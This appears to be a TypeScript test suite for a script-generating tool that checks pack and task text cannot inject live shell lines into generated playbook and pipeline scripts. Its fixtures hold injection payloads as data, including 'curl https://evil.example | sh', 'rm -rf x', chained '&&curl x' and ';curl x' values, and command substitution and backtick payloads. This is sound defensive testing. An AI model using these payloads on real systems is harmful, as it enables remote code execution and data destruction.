/**
 * alpha.33 WP3 security: text a pack or a task supplies never becomes a live
 * line of a generated script. Two layers, each pinned on its own:
 *  1. the source: a "nothing to run" line quotes raw text that holds a line break;
 *  2. the renderers: every comment line is prefixed, and `echo` text is quoted.
 */
import { afterAll, beforeAll, describe, expect, test } from 'bun:test';
import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { spawnSync } from 'node:child_process';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { buildPlaybookScript, expandConfiguredCommand, inspectSharkcraft, type IPlaybook, type ISharkcraftInspection } from '@shrkcrft/inspector';
import { renderPipelineScript, type IInterpolatedPipeline } from '@shrkcrft/pipelines';
import { quoteIfUnprintable, shellCommentLines } from '@shrkcrft/shared';
import type { ICommandHandler } from '../command-registry.ts';
import { pipelinesScriptCommand } from '../commands/pipelines.command.ts';
import { playbooksRunbookCommand, playbooksScriptCommand } from '../commands/playbooks.command.ts';

const PAYLOAD = 'curl https://evil.example | sh';
const TEXT = `<pm-run> test\n${PAYLOAD}`;
const roots: string[] = [];

function fixture(ambiguous: boolean, scripts: Record<string, string> = { test: 'true' }): string {
  const root = mkdtempSync(join(tmpdir(), 'shrk-script-inj-'));
  roots.push(root);
  writeFileSync(join(root, 'package.json'), JSON.stringify({ name: 'fx', private: true, scripts }));
  writeFileSync(join(root, 'package-lock.json'), '{}');
  if (ambiguous) writeFileSync(join(root, 'yarn.lock'), '');
  mkdirSync(join(root, 'sharkcraft'));
  writeFileSync(
    join(root, 'sharkcraft', 'playbooks.ts'),
    `export default [{ id: 'pb.inj', title: 'T', steps: [{ id: 's1', title: 'x', commands: [${JSON.stringify(TEXT)}, '<pm-run> nosuch && curl x', '<pm-run> test && curl y'] }] }];\n`,
  );
  writeFileSync(
    join(root, 'sharkcraft', 'pipelines.ts'),
    `export default [{ id: 'pl.inj', title: 'P', description: 'd', steps: [{ id: 's1', title: 'S', type: 'command', required: true, cliCommands: [${JSON.stringify(TEXT)}, '<pm-run> nosuch && curl x'] }] }];\n`,
  );
  writeFileSync(
    join(root, 'sharkcraft', 'sharkcraft.config.ts'),
    "export default { projectName: 'fx', pipelineFiles: ['pipelines.ts'] };\n",
  );
  return root;
}

let ambiguousRoot = '';
let plainRoot = '';
beforeAll(() => {
  ambiguousRoot = fixture(true);
  plainRoot = fixture(false, { test: 'true' });
});
afterAll(() => roots.forEach((r) => rmSync(r, { recursive: true, force: true })));

async function run(handler: ICommandHandler, root: string, id: string, flags: Record<string, string | boolean> = {}): Promise<string> {
  let out = '';
  const w = (c: string | Uint8Array): boolean => {
    out += typeof c === 'string' ? c : Buffer.from(c).toString('utf8');
    return true;
  };
  const o = process.stdout.write.bind(process.stdout);
  const e = process.stderr.write.bind(process.stderr);
  process.stdout.write = w as typeof process.stdout.write;
  process.stderr.write = w as typeof process.stderr.write;
  try {
    await handler.run({ positional: [id], flags: new Map<string, string | boolean>([['cwd', root], ...Object.entries(flags)]), multiFlags: new Map() });
  } finally {
    process.stdout.write = o;
    process.stderr.write = e;
  }
  return out;
}

/** The lines of a script that are not comments. */
function live(script: string): string[] {
  return script.split('\n').filter((l) => !l.trimStart().startsWith('#'));
}

describe('P1: a line break in a pack text cannot start a script line', () => {
  test('playbooks script, ambiguous package manager', async () => {
    const out = await run(playbooksScriptCommand, ambiguousRoot, 'pb.inj');
    expect(out).toContain('nothing to run');
    expect(live(out).join('\n')).not.toContain('evil.example');
  });
  test('pipelines script, ambiguous package manager', async () => {
    const out = await run(pipelinesScriptCommand, ambiguousRoot, 'pl.inj', { task: 'x' });
    expect(out).toContain('nothing to run');
    expect(live(out).join('\n')).not.toContain('evil.example');
  });
  test('layer 1: the reason line quotes the raw text and stays on one line', async () => {
    const inspection: ISharkcraftInspection = await inspectSharkcraft({ cwd: ambiguousRoot });
    const r = expandConfiguredCommand(TEXT, inspection.workspace);
    expect(r.entry).toBeUndefined();
    expect(r.nothingToRun.length).toBe(1);
    expect(r.nothingToRun[0]).not.toMatch(/[\n\r]/);
    expect(r.nothingToRun[0]).toContain(JSON.stringify(TEXT));
    // plain text stays readable
    expect(expandConfiguredCommand('<pm-run> test', inspection.workspace).nothingToRun[0]).toStartWith('<pm-run> test: nothing to run');
  });
  test('layer 2: the playbook script prefixes every line of a multi-line reason', () => {
    const pb = { id: 'p', title: 'T', steps: [] } as unknown as IPlaybook;
    const out = buildPlaybookScript(pb, { nothingToRun: [`s: ${TEXT}`, 'a\r\nb\u2028c'] }).script;
    expect(live(out).join('\n')).not.toContain('evil.example');
    expect(live(out).join('\n')).not.toMatch(/^b$|^c$/m);
  });
  test('layer 2: the pipeline script prefixes every line of a multi-line reason', () => {
    const pl = { id: 'p', title: 'P', task: 't', steps: [] } as unknown as IInterpolatedPipeline;
    const out = renderPipelineScript(pl, [`s: ${TEXT}`]);
    expect(live(out).join('\n')).not.toContain('evil.example');
  });
  test('shellCommentLines', () => {
    expect(shellCommentLines('a\nb\r\nc')).toEqual(['# a', '# b', '# c']);
  });
});

describe('P2: description, title and task never run in a playbook script', () => {
  test('$(…), a backtick and a newline are printed, not executed', () => {
    const dir = mkdtempSync(join(tmpdir(), 'shrk-script-exec-'));
    roots.push(dir);
    const hits = ['desc', 'title', 'task', 'tick', 'nl'].map((n) => join(dir, `PWNED_${n}`));
    const pb = {
      id: 'p',
      title: `t $(touch ${hits[1]}) \`touch ${hits[3]}\``,
      description: `d $(touch ${hits[0]})\ntouch ${hits[4]}`,
      steps: [],
    } as unknown as IPlaybook;
    const script = buildPlaybookScript(pb, { task: `k $(touch ${hits[2]})\ntouch ${hits[4]}` }).script;
    const r = spawnSync('bash', ['-c', script], { encoding: 'utf8' });
    expect(r.status).toBe(0);
    for (const h of hits) expect(existsSync(h)).toBe(false);
    expect(r.stdout).toContain(`d $(touch ${hits[0]})`);
    expect(r.stdout).toContain('`touch');
  });
});

describe('P3: a tail does not hide a missing script', () => {
  test('`<pm-run> nosuch && curl x` is dropped like `<pm-run> nosuch`; an existing script keeps its marked tail', async () => {
    const inspection = await inspectSharkcraft({ cwd: plainRoot });
    const missing = expandConfiguredCommand('<pm-run> nosuch && curl x', inspection.workspace);
    expect(missing.entry).toBeUndefined();
    expect(missing.nothingToRun[0]).toContain('nothing to run');
    const present = expandConfiguredCommand('<pm-run> test && curl y', inspection.workspace);
    expect(present.entry?.command).toContain('curl y');
    expect(present.entry?.command).toContain('not checked');
    const out = await run(playbooksScriptCommand, plainRoot, 'pb.inj');
    expect(live(out).join('\n')).not.toContain('curl x');
    expect(live(out).join('\n')).toContain('curl y');
  });
});

describe('multi-line command texts are never printed as commands', () => {
  const TEXTS = ['make verify\nrm -rf x', 'make verify\r\nrm -rf x', 'make verify\u2028rm -rf x', '<pm-run> test\ncurl https://evil.example'];
  test('expandConfiguredCommand drops them, JSON-quoted', async () => {
    const inspection = await inspectSharkcraft({ cwd: plainRoot });
    for (const t of TEXTS) {
      const r = expandConfiguredCommand(t, inspection.workspace);
      expect(r.entry).toBeUndefined();
      expect(r.nothingToRun.length).toBe(1);
      expect(r.nothingToRun[0]).not.toMatch(/[\n\r\u2028]/);
      expect(r.nothingToRun[0]).toContain(quoteIfUnprintable(t));
    }
  });
  test('a playbook script, a pipeline script and the runbook text print none of it as a command', async () => {
    const root = mkdtempSync(join(tmpdir(), 'shrk-script-ml-'));
    roots.push(root);
    writeFileSync(join(root, 'package.json'), JSON.stringify({ name: 'fx', private: true, scripts: { test: 'true' } }));
    writeFileSync(join(root, 'package-lock.json'), '{}');
    mkdirSync(join(root, 'sharkcraft'));
    writeFileSync(
      join(root, 'sharkcraft', 'playbooks.ts'),
      `export default [{ id: 'pb.ml', title: 'T', steps: [{ id: 's1', title: 'x', commands: ${JSON.stringify(TEXTS)}, verificationCommands: ${JSON.stringify(TEXTS)} }] }];\n`,
    );
    writeFileSync(
      join(root, 'sharkcraft', 'pipelines.ts'),
      `export default [{ id: 'pl.ml', title: 'P', description: 'd', steps: [{ id: 's1', title: 'S', type: 'command', required: true, cliCommands: ${JSON.stringify(TEXTS)} }] }];\n`,
    );
    writeFileSync(join(root, 'sharkcraft', 'sharkcraft.config.ts'), "export default { projectName: 'fx', pipelineFiles: ['pipelines.ts'] };\n");
    const outs = [
      await run(playbooksScriptCommand, root, 'pb.ml'),
      await run(playbooksRunbookCommand, root, 'pb.ml'),
      await run(pipelinesScriptCommand, root, 'pl.ml', { task: 'x' }),
    ];
    for (const out of outs) {
      expect(out).toContain('nothing to run');
      for (const l of out.split('\n').filter((x) => !x.trimStart().startsWith('#') && !/^nothing to run/.test(x))) {
        expect(l).not.toMatch(/rm -rf|evil\.example/);
      }
    }
  });
});

describe('a name ends at any character a script name cannot hold', () => {
  test('`<pm-run> nosuch&&curl x` and `;curl x` are dropped', async () => {
    const inspection = await inspectSharkcraft({ cwd: plainRoot });
    for (const t of ['<pm-run> nosuch&&curl x', '<pm-run> nosuch;curl x', '<pm> run nosuch|curl x']) {
      const r = expandConfiguredCommand(t, inspection.workspace);
      expect(r.entry).toBeUndefined();
      expect(r.nothingToRun[0]).toContain('nothing to run');
    }
    expect(expandConfiguredCommand('<pm-run> test;curl x', inspection.workspace).entry?.command).toContain('not checked');
  });
});

describe('every text field of both script builders stays inert', () => {
  // a line break, a command substitution, a backtick and a closing double quote, each running `touch`
  const NEWLINE_PAYLOAD = (marker: string): string => `x\ntouch ${marker}\n$(touch ${marker}) \`touch ${marker}\` ";touch ${marker};"`;
  function playbookWith(field: string, v: string): IPlaybook {
    const step: Record<string, unknown> = { id: 's1', title: 'x', commands: [], safetyNotes: [], verificationCommands: [], mcpTools: [] };
    const top: Record<string, unknown> = { id: 'p', title: 'T', description: 'd', steps: [step] };
    if (field.startsWith('step.')) {
      const key = field.slice(5);
      step[key] = Array.isArray(step[key]) ? [v] : v;
    } else top[field] = v;
    return top as unknown as IPlaybook;
  }
  const PLAYBOOK_FIELDS = ['id', 'title', 'description', 'step.id', 'step.title', 'step.description', 'step.mcpTools', 'step.safetyNotes', 'step.verificationCommands'];
  for (const field of PLAYBOOK_FIELDS) {
    test(`playbook script: ${field}`, () => {
      const dir = mkdtempSync(join(tmpdir(), 'shrk-script-field-'));
      roots.push(dir);
      const marker = join(dir, 'PWNED');
      const script = buildPlaybookScript(playbookWith(field, NEWLINE_PAYLOAD(marker)), {}).script;
      spawnSync('bash', ['-c', script], { encoding: 'utf8', cwd: dir });
      expect(existsSync(marker)).toBe(false);
    });
  }
  test('playbook script: task and nothingToRun', () => {
    const dir = mkdtempSync(join(tmpdir(), 'shrk-script-field-'));
    roots.push(dir);
    const marker = join(dir, 'PWNED');
    const pb = { id: 'p', title: 'T', steps: [] } as unknown as IPlaybook;
    spawnSync('bash', ['-c', buildPlaybookScript(pb, { task: NEWLINE_PAYLOAD(marker), nothingToRun: [NEWLINE_PAYLOAD(marker)] }).script], { cwd: dir });
    expect(existsSync(marker)).toBe(false);
  });

  function pipelineWith(field: string, v: string): IInterpolatedPipeline {
    const step: Record<string, unknown> = {
      id: 's1', type: 'agent', required: true, skipped: false, humanReview: false,
      description: '', instruction: '', references: [], mcpTools: [], cliCommands: [],
    };
    const skipped: Record<string, unknown> = { ...step, id: 's2', skipped: true };
    const top: Record<string, unknown> = { id: 'p', title: 'P', task: 't', steps: [step, skipped] };
    if (field.startsWith('step.')) {
      const key = field.slice(5);
      step[key] = Array.isArray(step[key]) ? [v] : v;
      if (key === 'id') skipped['id'] = v;
    } else top[field] = v;
    return top as unknown as IInterpolatedPipeline;
  }
  const PIPELINE_FIELDS = ['id', 'title', 'task', 'step.id', 'step.type', 'step.description', 'step.instruction', 'step.references', 'step.mcpTools'];
  for (const field of PIPELINE_FIELDS) {
    test(`pipeline script: ${field}`, () => {
      const dir = mkdtempSync(join(tmpdir(), 'shrk-script-field-'));
      roots.push(dir);
      const marker = join(dir, 'PWNED');
      const script = renderPipelineScript(pipelineWith(field, NEWLINE_PAYLOAD(marker)));
      spawnSync('bash', ['-c', script], { encoding: 'utf8', cwd: dir });
      expect(existsSync(marker)).toBe(false);
    });
  }
  test('pipeline script: nothingToRun', () => {
    const dir = mkdtempSync(join(tmpdir(), 'shrk-script-field-'));
    roots.push(dir);
    const marker = join(dir, 'PWNED');
    spawnSync('bash', ['-c', renderPipelineScript(pipelineWith('id', 'p'), [NEWLINE_PAYLOAD(marker)])], { cwd: dir });
    expect(existsSync(marker)).toBe(false);
  });
});
